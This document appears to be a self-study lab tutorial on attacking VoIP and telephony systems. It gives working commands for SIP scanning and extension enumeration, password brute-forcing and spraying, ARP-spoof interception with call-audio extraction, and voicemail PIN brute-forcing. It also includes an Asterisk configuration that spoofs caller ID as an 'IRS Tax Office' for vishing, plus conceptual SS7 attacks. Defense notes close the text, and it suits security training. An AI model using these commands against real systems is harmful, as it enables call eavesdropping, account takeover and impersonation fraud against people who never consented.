# VoIP & Telephony Hacking — Lab

## Overview

VoIP (Voice over IP) is everywhere — offices, call centers, consumer phones. SIP (Session Initiation Protocol) is often exposed to the internet with no authentication. SS7 (Signaling System 7) underpins global telecom. All labs against your **own PBX or VoIP infrastructure**.

---

## 1. SIP Protocol Basics

```
REGISTER — Register a SIP phone
INVITE  — Initiate a call
ACK     — Confirm call setup
BYE     — End a call
CANCEL  — Cancel a pending call
OPTIONS — Query capabilities
MESSAGE — Send instant message
```

### SIP message format

```
INVITE sip:1000@192.168.1.10 SIP/2.0
Via: SIP/2.0/UDP 192.168.1.20:5060
From: <sip:attacker@192.168.1.20>
To: <sip:1000@192.168.1.10>
Call-ID: abc123@192.168.1.20
CSeq: 1 INVITE
Contact: <sip:attacker@192.168.1.20>
Content-Type: application/sdp
```

---

## 2. SIP Reconnaissance

### SIP scanner — find VoIP devices

```bash
# Install sipscan/sipping tools
git clone https://github.com/EnableSecurity/sipvicious.git
cd sipvicious
pip install .

# Scan for SIP devices on a network
svmap.py 192.168.1.0/24

# Scan with specific port
svmap.py -p 5060,5061 192.168.1.0/24

# Scan a specific IP range
svmap.py 192.168.1.100-254
```

### Enumerate SIP extensions

```bash
# Use OPTIONS ping to find valid extensions
svcrack.py -u 1000 -r 1 192.168.1.10

# Enumerate extensions with INVITE
for ext in $(seq 1000 1100); do
    result=$(timeout 2 sipdig -e $ext 192.168.1.10 2>/dev/null)
    if [ -n "$result" ]; then
        echo "Extension $ext: $result"
    fi
done
```

### Identify PBX type

```bash
# Send OPTIONS request to fingerprint the PBX
svwar.py -e 1000 192.168.1.10

# Or manually
python3 << 'EOF'
import socket

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
options = (
    "OPTIONS sip:192.168.1.10 SIP/2.0\r\n"
    "Via: SIP/2.0/UDP 192.168.1.20:5060\r\n"
    "From: <sip:test@192.168.1.20>\r\n"
    "To: <sip:test@192.168.1.10>\r\n"
    "Call-ID: test123\r\n"
    "CSeq: 1 OPTIONS\r\n"
    "Max-Forwards: 70\r\n"
    "Content-Length: 0\r\n\r\n"
)
sock.sendto(options.encode(), ("192.168.1.10", 5060))
response = sock.recv(1024)
print(response.decode())
# Response headers often reveal PBX type: Asterisk, FreeSWITCH, Cisco, etc.
EOF
```

---

## 3. SIP Extension Brute Force

### Password cracking on SIP registrations

```bash
# Use svcrack from sipvicious
svcrack.py -u 1000 -w /usr/share/wordlists/rockyou.txt 192.168.1.10

# Or with hydra
hydra -l 1000 -P /usr/share/wordlists/rockyou.txt sip://192.168.1.10
```

### Dictionary attack on extensions

```bash
#!/bin/bash
# Extension enumeration + password spray
EXTENSIONS=(1000 1001 1002 1003 1010 1020 2000 3000)
PASSWORD="1234"

for ext in "${EXTENSIONS[@]}"; do
    result=$(timeout 2 sipdig -e $ext -p $PASSWORD 192.168.1.10 2>/dev/null)
    if echo "$result" | grep -q "authorized"; then
        echo "CREDENTIALS: $ext / $PASSWORD"
    fi
done
```

---

## 4. Call Interception & Eavesdropping

### Register as a rogue phone

```bash
# If you have valid credentials for extension 1000:
# Configure a SIP client (Zoiper, Linphone, etc.) with:
#   Username: 1000
#   Password: cracked_password
#   Server:   192.168.1.10
# Now you receive calls meant for extension 1000
```

### ARP spoof + VoIP capture

```bash
# MITM the PBX and phone traffic
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.100
sudo arpspoof -i eth0 -t 192.168.1.100 192.168.1.10

# Capture RTP (audio) traffic
sudo tcpdump -i eth0 portrange 10000-20000 -w voip_capture.pcap

# Extract audio from Wireshark
# Telephony → RTP → Stream Analysis → Play Streams
# Or with Wireshark CLI:
tshark -r voip_capture.pcap -Y "rtp" -T fields -e rtp.payload | \
  xxd -r -p | sox -t raw -r 8000 -e mu-law -b 8 - output.wav
```

### Decrypt SRTP (if you have the key)

```bash
# Wireshark → Edit → Preferences → Protocols → SRTP
# Add master key if you have it
# Usually derived from SIP authentication (ZRTP or SDES)
```

---

## 5. Vishing & Caller ID Spoofing

### Spoof caller ID with Asterisk

```bash
# Install Asterisk PBX
sudo apt install -y asterisk

# Configure SIP trunk with spoofed caller ID
cat >> /etc/asterisk/sip.conf << 'EOF'
[spoof-trunk]
type=peer
host=YOUR_SIP_PROVIDER
context=default
callerid="IRS Tax Office" <8005550199>
EOF

# Dial plan
cat >> /etc/asterisk/extensions.conf << 'EOF'
[default]
exten => _X.,1,Dial(SIP/${EXTEN}@spoof-trunk)
EOF

# Make a call with spoofed caller ID
asterisk -rx "channel originate SIP/15551234567@spoof-trunk application echo"
```

### Using online VoIP providers

```bash
# Some providers allow outgoing caller ID changes:
# Twilio: set caller ID per call
# Plivo: set caller ID per call
# DIDWW: international DID provisioning

# Twilio CLI example
twilio api:core:calls:create \
  --from "+18005551234" \
  --to "+15551234567" \
  --url "http://demo.twilio.com/docs/voice.xml"
```

---

## 6. SS7 Attacks (Conceptual)

SS7 is the backbone protocol telecom carriers use to route calls and SMS.

### SS7 attack types

```
1. SMS Interception — Redirect SMS to attacker's SMSC
2. Call Forwarding — Forward victim's calls to attacker
3. Location Tracking — Determine victim's cell tower
4. Denial of Service — De-register victim from network
5. Fraud — Make calls charged to victim's account
```

### SS7 prerequisites

```bash
# Requires:
#   - SS7/SIGTRAN connectivity (usually through a carrier partner)
#   - A Signaling Transfer Point (STP) or Softswitch
#   - SS7 toolkits (OpenSS7, Osmocom, etc.)

# This is not reproducible at home without carrier access
# But understanding it is critical for telecom security
```

---

## 7. Voicemail Hacking

Many voicemail systems still use default PINs (0000, 1234, last 4 digits of extension).

```bash
# Brute force voicemail PIN
for pin in $(seq 0 9999); do
    pin=$(printf "%04d" $pin)
    # Call the extension, wait for voicemail prompt
    # Enter PIN
    # If successful, you have access to all messages
    
    # Using SIP:
    echo "PIN attempt: $pin"
    # Automate with python + SIP library
done
```

### Common voicemail PINs

```bash
# Most common: 0000, 1111, 1234, 2222, 3333
# Extension number itself
# Extension number backwards
# Dates (0101, 1201, 1984)
# Default: 0000 (most common)
```

---

## 8. Full Lab Script

```bash
#!/bin/bash
# VoIP hacking lab

echo "========================================="
echo "VoIP & Telephony Hacking Lab"
echo "========================================="

# 1. Set up a local Asterisk PBX for testing
echo ""
echo "[1] Setting up local PBX..."
if command -v asterisk &>/dev/null; then
    echo "  Asterisk installed"
else
    echo "  Install: sudo apt install -y asterisk"
fi

# 2. Install VoIP tools
echo ""
echo "[2] Installing VoIP tools..."
pip install sipvicious 2>/dev/null || echo "  pip install sipvicious"

# 3. Scan local network for SIP devices
echo ""
echo "[3] Scanning for SIP devices..."
which svmap &>/dev/null && svmap.py 192.168.1.0/24 2>/dev/null || \
  echo "  Run: svmap.py 192.168.1.0/24"

# 4. Check for exposed SIP on the internet (your own IP)
echo ""
echo "[4] Checking your own IP for exposed SIP..."
which nmap &>/dev/null && nmap -sU -p 5060 YOUR_IP 2>/dev/null || \
  echo "  nmap -sU -p 5060 YOUR_IP"

# 5. SIP details reference
echo ""
echo "[5] SIP vulnerability checks:"
echo "  - Default passwords? (1000/1234)"
echo "  - SIP exposed to internet? (port 5060 UDP)"
echo "  - Extensions enumerable? (OPTIONS ping)"
echo "  - RTP unencrypted? (no SRTP)"
echo "  - Voicemail default PIN? (0000)"
echo "  - Caller ID spoofable? (no STIR/SHAKEN)"

echo ""
echo "[6] Common SIP ports:"
echo "  5060 — SIP UDP"
echo "  5061 — SIP TLS"
echo "  5161 — SIP (Asterisk)"
echo "  10000-20000 — RTP (audio streams)"

echo ""
echo "[+] Lab complete."
```

---

## VoIP Security Tools

| Tool | Purpose |
|---|---|
| **SIPVicious** | SIP scanning, extension enum, password cracking |
| **Wireshark** | RTP/SIP packet analysis, audio extraction |
| **Asterisk** | PBX software (for testing) |
| **FreeSWITCH** | Open-source PBX/softswitch |
| **SIPp** | SIP traffic generator and testing |
| **Metasploit** | VoIP auxiliary modules |

---

## Defense Notes

- **Never expose SIP (UDP 5060) to the internet** — use a VPN or SIP TLS with strong auth
- **Fail2ban for SIP** — blocks brute force attempts
- **SRTP for audio encryption** — prevents eavesdropping
- **STIR/SHAKEN** — caller ID authentication (prevents spoofing)
- **Strong voicemail PINs** — no defaults, no extension numbers
- **Geographic IP restrictions** — only allow calls from expected regions
- **Rate limiting** — prevent toll fraud (calling premium numbers)
- After this lab: scan your own PBX with SIPVicious and see what leaks
